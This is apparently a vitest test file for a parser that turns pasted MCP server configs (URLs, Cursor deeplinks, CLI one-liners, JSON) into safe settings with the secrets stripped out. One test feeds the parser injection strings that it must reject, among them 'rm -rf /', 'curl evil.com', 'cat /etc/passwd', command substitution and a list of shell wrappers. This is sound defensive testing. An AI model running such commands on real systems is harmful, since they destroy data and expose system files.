import { EventEmitter } from 'node:events';
import { PassThrough } from 'node:stream';
import { describe, expect, test } from 'vitest';
import {
  assertSafeStdioCommand,
  MCP_PASTE_PROBE_TIMEOUT_MS,
  PasteParseError,
  parseMcpPaste,
  tokenizeShellCommand,
} from '../src/services/mcp-paste-parser.js';
import { probeMcpPasteTarget } from '../src/services/mcp-servers.js';
import { bootServer } from './helpers.js';

describe('P2-4 Universal Single-Box MCP Paste Parser', () => {
  test('(a) parses bare https:// and http:// URLs and strips query/userinfo secrets', () => {
    const basic = parseMcpPaste('  https://mcp.linear.app/mcp  ');
    expect(basic.primary).toMatchObject({
      kind: 'http',
      sourceFormat: 'url',
      name: 'linear',
      slug: 'linear',
      url: 'https://mcp.linear.app/mcp',
      requiredSecrets: [],
    });

    const withCreds = parseMcpPaste(
      'https://user:rawpass@api.example.com/mcp?token=secret123&mode=fast',
    );
    expect(withCreds.primary.url).toBe('https://api.example.com/mcp?mode=fast');
    expect(withCreds.primary.url).not.toContain('rawpass');
    expect(withCreds.primary.url).not.toContain('secret123');
    expect(withCreds.primary.requiredSecrets).toEqual(['MCP_URL_CREDENTIAL', 'TOKEN']);
  });

  test('(b) parses cursor://anysphere.cursor-deeplink/mcp/install?... with base64 JSON', () => {
    const config = {
      command: 'npx',
      args: ['-y', '@linear/mcp-server'],
      env: { LINEAR_API_KEY: '${LINEAR_API_KEY}' },
    };
    const encoded = encodeURIComponent(
      Buffer.from(JSON.stringify(config), 'utf8').toString('base64'),
    );
    const url = `cursor://anysphere.cursor-deeplink/mcp/install?name=Linear&config=${encoded}`;

    const parsed = parseMcpPaste(url);
    expect(parsed.primary).toMatchObject({
      kind: 'stdio',
      sourceFormat: 'cursor-deeplink',
      name: 'Linear',
      slug: 'linear',
      command: 'npx',
      args: ['-y', '@linear/mcp-server'],
      env: { LINEAR_API_KEY: '${LINEAR_API_KEY}' },
      requiredSecrets: ['LINEAR_API_KEY'],
    });
  });

  test('(c) parses claude / codex / gemini mcp add CLI one-liners', () => {
    const claudeHttp = parseMcpPaste(
      'claude mcp add --transport http --header "Authorization: Bearer ${STRIPE_KEY}" stripe https://mcp.stripe.com',
    );
    expect(claudeHttp.primary).toMatchObject({
      kind: 'http',
      sourceFormat: 'cli',
      name: 'stripe',
      url: 'https://mcp.stripe.com/',
      headers: { Authorization: 'Bearer ${STRIPE_KEY}' },
      requiredSecrets: ['STRIPE_KEY'],
    });

    const claudeHttpTrailingHeader = parseMcpPaste(
      'claude mcp add --transport http linear https://mcp.linear.app/mcp --header "Authorization: Bearer $LINEAR_API_KEY"',
    );
    expect(claudeHttpTrailingHeader.primary).toMatchObject({
      kind: 'http',
      sourceFormat: 'cli',
      name: 'linear',
      url: 'https://mcp.linear.app/mcp',
      headers: { Authorization: 'Bearer $LINEAR_API_KEY' },
      requiredSecrets: ['LINEAR_API_KEY'],
    });

    const codexStdio = parseMcpPaste(
      'codex mcp add -e GITHUB_TOKEN=$GITHUB_TOKEN github -- npx -y @modelcontextprotocol/server-github',
    );
    expect(codexStdio.primary).toMatchObject({
      kind: 'stdio',
      sourceFormat: 'cli',
      name: 'github',
      command: 'npx',
      args: ['-y', '@modelcontextprotocol/server-github'],
      env: { GITHUB_TOKEN: '$GITHUB_TOKEN' },
      requiredSecrets: ['GITHUB_TOKEN'],
    });

    const geminiStdio = parseMcpPaste(
      'gemini mcp add --env NOTION_TOKEN=ntn_raw_secret_value notion uvx mcp-notion',
    );
    expect(geminiStdio.primary.kind).toBe('stdio');
    expect(geminiStdio.primary.sourceFormat).toBe('cli');
    expect(geminiStdio.primary.command).toBe('uvx');
    // Raw secret value is NEVER stored in parsed config
    expect(JSON.stringify(geminiStdio)).not.toContain('ntn_raw_secret_value');
    expect(geminiStdio.primary.env).toEqual({ NOTION_TOKEN: '${NOTION_TOKEN}' });
    expect(geminiStdio.primary.requiredSecrets).toEqual(['NOTION_TOKEN']);
  });

  test('(d) parses direct npx / uvx / docker / node / python commands', () => {
    const npx = parseMcpPaste('LINEAR_API_KEY=$LINEAR_API_KEY npx -y @linear/mcp-server');
    expect(npx.primary).toMatchObject({
      kind: 'stdio',
      sourceFormat: 'direct-command',
      command: 'npx',
      args: ['-y', '@linear/mcp-server'],
      env: { LINEAR_API_KEY: '$LINEAR_API_KEY' },
      requiredSecrets: ['LINEAR_API_KEY'],
    });

    const docker = parseMcpPaste('docker run -i --rm ghcr.io/github/github-mcp-server');
    expect(docker.primary).toMatchObject({
      kind: 'stdio',
      sourceFormat: 'direct-command',
      command: 'docker',
      args: ['run', '-i', '--rm', 'ghcr.io/github/github-mcp-server'],
    });

    const python = parseMcpPaste('python3 /opt/mcp/server.py --port 3000');
    expect(python.primary).toMatchObject({
      kind: 'stdio',
      sourceFormat: 'direct-command',
      command: 'python3',
      args: ['/opt/mcp/server.py', '--port', '3000'],
    });
  });

  test('(e) parses full JSON/JSONC { mcpServers }, headless "name": { ... } fragment, and bare object', () => {
    const jsonc = `
      // Cursor/Claude config with comments & trailing commas
      {
        "mcpServers": {
          "Linear": {
            /* block comment */
            "url": "https://mcp.linear.app/mcp",
            "headers": {
              "Authorization": "Bearer \${LINEAR_TOKEN}",
            },
          },
          "Filesystem": {
            "command": "npx",
            "args": ["-y", "@modelcontextprotocol/server-filesystem", "/tmp"],
          },
        },
      }
    `;
    const full = parseMcpPaste(jsonc);
    expect(full.servers).toHaveLength(2);
    expect(full.primary).toMatchObject({
      kind: 'http',
      sourceFormat: 'json',
      name: 'Linear',
      slug: 'linear',
      requiredSecrets: ['LINEAR_TOKEN'],
    });
    expect(full.servers[1]).toMatchObject({
      kind: 'stdio',
      name: 'Filesystem',
      command: 'npx',
    });

    const fragment = parseMcpPaste(`
      "slack": {
        "command": "npx",
        "args": ["-y", "@modelcontextprotocol/server-slack"],
        "env": { "SLACK_BOT_TOKEN": "\${SLACK_BOT_TOKEN}" }
      }
    `);
    expect(fragment.primary).toMatchObject({
      kind: 'stdio',
      sourceFormat: 'json-fragment',
      name: 'slack',
      requiredSecrets: ['SLACK_BOT_TOKEN'],
    });

    const bare = parseMcpPaste('{ "command": "uvx", "args": ["mcp-server-git"] }');
    expect(bare.primary).toMatchObject({
      kind: 'stdio',
      sourceFormat: 'json',
      command: 'uvx',
      args: ['mcp-server-git'],
    });
  });

  test('5-layer command-injection guard rejects control chars, metacharacters, command subst, and shell wrappers', () => {
    // Layer 1: control chars / NUL / newlines
    expect(() => tokenizeShellCommand('npx\x00 -y foo')).toThrow(PasteParseError);
    expect(() => assertSafeStdioCommand('npx', ['-y', 'foo\nrm -rf /'])).toThrow(PasteParseError);

    // Layer 2: shell metacharacters and command substitution
    expect(() => parseMcpPaste('npx -y foo; rm -rf /')).toThrow(PasteParseError);
    expect(() => parseMcpPaste('npx -y foo && curl evil.com')).toThrow(PasteParseError);
    expect(() => parseMcpPaste('npx -y foo | cat /etc/passwd')).toThrow(PasteParseError);
    expect(() => parseMcpPaste('npx -y "$(whoami)"')).toThrow(PasteParseError);
    expect(() => parseMcpPaste('npx -y `id`')).toThrow(PasteParseError);
    expect(() => parseMcpPaste('npx -y foo > /tmp/out')).toThrow(PasteParseError);

    // Layer 4: forbidden shell wrappers & -c / /c flags
    for (const shell of [
      'sh',
      'bash',
      'zsh',
      'dash',
      'fish',
      'cmd',
      'powershell',
      'pwsh',
      'eval',
    ]) {
      expect(() => assertSafeStdioCommand(shell, ['-c', 'echo hi'])).toThrow(PasteParseError);
      expect(() =>
        parseMcpPaste(JSON.stringify({ command: shell, args: ['-c', 'echo hi'] })),
      ).toThrow(PasteParseError);
    }
    expect(() => assertSafeStdioCommand('node', ['-c', 'console.log(1)'])).toThrow(PasteParseError);
  });

  test('8s bounded probe returns needs_reauth on 401 and 403', async () => {
    const target = parseMcpPaste('https://mcp.linear.app/mcp').primary;

    const r401 = await probeMcpPasteTarget(target, {
      timeoutMs: 2_000,
      fetchImpl: async () => new Response('Unauthorized', { status: 401 }),
    });
    expect(r401).toEqual({
      status: 'needs_reauth',
      httpStatus: 401,
      message: 'Authentication required (HTTP 401)',
    });

    const r403 = await probeMcpPasteTarget(target, {
      timeoutMs: 2_000,
      fetchImpl: async () => new Response('Forbidden', { status: 403 }),
    });
    expect(r403).toEqual({
      status: 'needs_reauth',
      httpStatus: 403,
      message: 'Access forbidden — check API key or permissions (HTTP 403)',
    });
  });

  test('8s bounded stdio probe uses shell: false, handles JSON-RPC handshake, and kills process tree on timeout', async () => {
    expect(MCP_PASTE_PROBE_TIMEOUT_MS).toBe(8_000);
    const target = parseMcpPaste('npx -y @linear/mcp-server').primary;

    // 1. Successful stdio handshake
    let capturedShellOpt: unknown;
    const okResult = await probeMcpPasteTarget(target, {
      timeoutMs: 1_000,
      killProcessTreeFn: () => {},
      spawnFn: ((_cmd: string, _args: readonly string[], opts: { shell?: unknown }) => {
        capturedShellOpt = opts.shell;
        const proc = new EventEmitter() as EventEmitter & {
          pid: number;
          stdin: PassThrough;
          stdout: PassThrough;
          stderr: PassThrough;
          kill: () => boolean;
        };
        proc.pid = 42424;
        proc.stdin = new PassThrough();
        proc.stdout = new PassThrough();
        proc.stderr = new PassThrough();
        proc.kill = () => true;

        proc.stdin.on('data', (chunk: Buffer) => {
          const lines = chunk.toString().split('\n').filter(Boolean);
          for (const line of lines) {
            const msg = JSON.parse(line) as { id?: number; method?: string };
            if (msg.method === 'initialize') {
              proc.stdout.write(
                `${JSON.stringify({ jsonrpc: '2.0', id: 1, result: { protocolVersion: '2024-11-05' } })}\n`,
              );
            } else if (msg.method === 'tools/list') {
              proc.stdout.write(
                `${JSON.stringify({
                  jsonrpc: '2.0',
                  id: 2,
                  result: { tools: [{ name: 'linear_search', description: 'Search issues' }] },
                })}\n`,
              );
            }
          }
        });
        return proc;
      }) as never,
    });
    expect(capturedShellOpt).toBe(false);
    expect(okResult).toMatchObject({
      status: 'connected',
      toolCount: 1,
      tools: [{ name: 'linear_search', description: 'Search issues' }],
    });

    // 2. Timeout triggers AbortController + killProcessTree(pid)
    const killedPids: number[] = [];
    const timeoutResult = await probeMcpPasteTarget(target, {
      timeoutMs: 40,
      killProcessTreeFn: (pid) => {
        killedPids.push(pid);
      },
      spawnFn: (() => {
        const proc = new EventEmitter() as EventEmitter & {
          pid: number;
          stdin: PassThrough;
          stdout: PassThrough;
          stderr: PassThrough;
          kill: () => boolean;
        };
        proc.pid = 98765;
        proc.stdin = new PassThrough();
        proc.stdout = new PassThrough();
        proc.stderr = new PassThrough();
        proc.kill = () => true;
        return proc;
      }) as never,
    });
    expect(timeoutResult).toMatchObject({
      status: 'error',
      statusReason: 'timeout',
    });
    expect(killedPids).toEqual([98765]);
  });

  test('POST /api/teams/:id/mcp-servers/parse-paste parses and optionally probes', async () => {
    const s = bootServer({
      mcpFetch: async () => new Response('Unauthorized', { status: 401 }),
    });
    const res = await s.app.request(`/api/teams/${s.team.id}/mcp-servers/parse-paste`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        input: 'claude mcp add --transport http linear https://mcp.linear.app/mcp',
        probe: true,
      }),
    });
    expect(res.status).toBe(200);
    const data = (await res.json()) as {
      parsed: { primary: { kind: string; name: string; url: string } };
      probe: { status: string; httpStatus?: number };
    };
    expect(data.parsed.primary).toMatchObject({
      kind: 'http',
      name: 'linear',
      url: 'https://mcp.linear.app/mcp',
    });
    expect(data.probe).toMatchObject({
      status: 'needs_reauth',
      httpStatus: 401,
    });
    s.dispose();
  });
});
